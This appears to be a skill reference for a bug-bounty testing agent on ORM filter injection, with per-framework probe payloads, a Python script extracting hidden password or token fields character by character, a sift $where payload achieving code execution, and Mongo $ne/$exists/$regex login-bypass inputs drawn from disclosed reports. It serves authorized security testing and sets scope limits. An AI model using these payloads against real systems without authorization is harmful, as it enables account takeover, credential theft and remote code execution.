---
name: orm_leak
description: ORM filter injection and ORM leaks — user-controlled filter keys in Django, Prisma, Ransack, Sequelize, TypeORM, sift/Mongo-style query objects, leaking hidden fields character by character and reaching RCE through query operators
---

# ORM Leak / Filter Injection

Not SQL injection: the query is built safely, but the **attacker chooses the
filter keys or operators**. Search, list and export endpoints that pass request
parameters straight into an ORM's filter (`Model.objects.filter(**request.GET)`,
`prisma.user.findMany({where: req.body})`, `User.ransack(params[:q])`) let you
filter on fields you are not allowed to see — password hashes, reset tokens,
API keys, emails of other users — and recover them one character at a time from
whether results come back.

## Attack surface

- List/search/filter/sort endpoints: `?filter[...]`, `?where=`, `?q[...]=` (Ransack), `?search=`, `?ordering=`, GraphQL `where:`/`filter:` input objects, JSON bodies on `/search`.
- Admin list views, exports, autocomplete, "find user", REST frameworks with generic filtering (DRF `django-filter`, Strapi, Directus, Hasura, PostgREST, Supabase `?column=op.value`).
- Mongo-style query objects evaluated by libraries such as `sift`, `mingo`, `json-rules-engine` in Node — `$where` there can mean code execution.

## Detection — probe and signal

First learn which keys reach the ORM: add an unknown key and compare. An error
naming the field ("Cannot resolve keyword 'x' into field. Choices are: …") lists
the model's fields for you.

| Framework | Probe | Vulnerable signal |
|---|---|---|
| Django | `?username=admin` → `?password__startswith=pbkdf2` / `?owner__password__startswith=a` | results returned only when the prefix matches |
| Django | `?created_by__user__email__contains=@` | relational traversal into other models |
| Django | `?password__regex=^(a+)+$` | ReDoS-based timing oracle on databases that support regex |
| Prisma | `{"where":{"resetToken":{"startsWith":"a"}}}` or `{"where":{"author":{"is":{"password":{"startsWith":"$2b$"}}}}}` | conditional results |
| Prisma | `{"select":{"password":true}}`, `{"include":{"secrets":true}}` in a pass-through query | hidden fields returned directly |
| Ransack (Rails) | `?q[reset_password_token_start]=a`, `?q[user_encrypted_password_start]=$2a$` | conditional results (Ransack ≥ 4 requires allowlisting — check version) |
| Sequelize/TypeORM | `{"where":{"apiKey":{"$like":"a%"}}}`, `{"where":{"password":{"[Op.startsWith]":"a"}}}` | conditional results |
| PostgREST / Supabase | `?api_key=like.a*`, `?select=*,secret_field` | conditional or direct leak (see `technologies/supabase`) |
| Hasura / generic GraphQL | `users(where:{password_hash:{_like:"a%"}})` | conditional results |
| sift / Mongo-style (Node) | `{"$where":"this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')"}` | code execution (Mozilla Taskcluster #3782701) |
| Any | `?ordering=password` / `?sort=reset_token` | result order changes with the hidden value — slower but still an oracle |

## Extraction

Script it — one request per candidate character, keep the prefix that returns rows:

```python
import string, requests
s = requests.Session(); s.cookies.set("session", "A_SESSION")
alphabet = string.ascii_letters + string.digits + "$./=+-_"
prefix = ""
while True:
    for ch in alphabet:
        r = s.get("https://target.com/api/articles",
                  params={"created_by__user__password__startswith": prefix + ch})
        if r.json().get("count", 0) > 0:
            prefix += ch; print(prefix); break
    else:
        break
```

Scope the filter so only **your victim test account's** row can match (e.g. add
`created_by__id=<V id>`), and stop once you have enough characters to prove the
point (a hash prefix like `pbkdf2_sha256$600000$` plus a few salt chars, or a
full reset token from your own victim account that you then use).

Reference: `search_payload_reference(query="django relational filter", topic="orm_leak")`.

## Real-world patterns

`search_disclosed_reports(query="filter where operator")` and `query="ransack"`:

- Mozilla #3782701 — unauthenticated RCE through a GraphQL filter argument evaluated by sift `$where`.
- GitLab #509924 — model serialization exposed every runner token (same family: the API returned fields it should never select).

## Proof standard

- Show the oracle: two requests that differ only in the guessed character, one returning a row, one not.
- Recover a secret belonging to **your own second account** (reset token you then use, or hash prefix you compare against a known password), and show the extraction script and its output.
- For direct `select`/`include` leaks, the response containing the hidden field of another account you own.

## Anti-patterns

- Calling every filterable field a vuln — filtering on public fields is the feature.
- Extracting real users' password hashes or tokens. Constrain to your accounts and stop at proof.
- Hammering with thousands of requests; a full token at ~40 chars × ~70 candidates is ~2,800 requests — prefer proving with a short prefix plus using a token from your own account.

## Tells from disclosed reports

The library's real cases are Mongo operator objects and ORM finder abuse; ~20 reports, almost all Rocket.Chat plus a few Node modules and Rails/GitLab. Only Mozilla #3782701 paid ($12,000); the rest are 0 bounty but critical/high accepted.

- **Replace any string identifier with `{"$regex": ...}`.** The parameter reaches `findOne({_id: x})` unchecked, so the first match is used. `getPasswordPolicy` (callable unauthenticated via `/api/v1/method.callAnon`) leaked the password-reset token one character at a time with `{"$regex":"^A"}`, success vs error as the oracle (Rocket.Chat #1130721, critical); `validateInviteToken`, `getS3FileUrl`, `getReadReceipts`, `livechat:loginByToken` and `pinMessage` did the same for invite tokens, file URLs, message IDs and visitor tokens (#1071102, #1458020, #1377105, #2580062, #1062538). Probe each id/token field with `{"$regex":".*"}` and compare to a nonexistent literal.
- **A `$regex` object also defeats the authorization lookup.** `getUsersOfRoom` checked access on the first room matching the regex, then used the raw `rid` later to list members of every match (#1410357). Check handlers that validate then re-query with the same untyped input.
- **Login and token handlers: `{"$exists":false}` / `{"$ne":null}` logs you in as the first user.** POST `/api/v1/login` with `{"loginToken":{"$exists":false}}` returned an authToken for `rocket.cat` (#1447619, critical); `?access_token[$ne]=null` on an OAuth path matched the first stored token, affected most 7.x/8.x lines (#3564655, critical, 100 upvotes). In query strings use `t[$ne]=x` (qs bracket syntax): the flintcms `/verify?t[$ne]=a` redirected to `/sp/[object Object]`, `t[$eq]=a` to login, so differing redirects proved the injection, then `t[$regex]=^a` leaked the reset token (#386807). express-cart's customer and admin login leaked all emails the same way from the JSON body (#397445).
- **Whole-query parameters are worse than single fields.** Rocket.Chat `users.list?query={...}` took a raw Mongo query; `{"$where":"this.roles.includes('admin') && /^A/.test(this.services.password.reset.token)"}` built an oracle on any field including 2FA secrets (#1130874). Mozilla's GraphQL `filter` went into `sift` and `$where` string compiled via `new Function`, so a single unauthenticated POST gave Node RCE and full environment secrets (#3782701, $12,000).
- **Ruby: params become unexpected query shapes.** Rails JSON `{"token":[null]}` or `{}` made `find_by(token: params[:token])` run `IN (NULL)` / drop the WHERE (CVE-2016-6317 bypass notice, #139321). GitLab passed the `state` param to `public_send` on the relation, so `state=delete_all` (and other zero-arg relation methods) executed (#186194); probe with an unknown method name and read the 500.
- **Raw args concatenated into a query builder.** WordPress BuddyPress groups search passed `show_hidden` through an unencoded query string into the groups query and listed hidden groups unauthenticated (#282176); ask which query args a front-end AJAX handler lets you add.
- **Mass-assignment cousin.** Rails `accepts_nested_attributes_for ... reject_if` could be skipped by adding `_destroy` (#90457); check nested-attribute and association params the same way you check filters.
- **Sibling endpoints with the same sink.** After one Meteor/REST method falls, grep for the same model call in neighbours (`chat.getThreadsList`, DDP `getThreadsList/getThreadMessages`, unread-message and action-link handlers: #1446767, #3852135, #1063114, #1406953). They were filed as separate reports.
- No Prisma, Sequelize, Ransack or Django `__startswith` report exists in this library; the table above is from the technique, not from payouts.
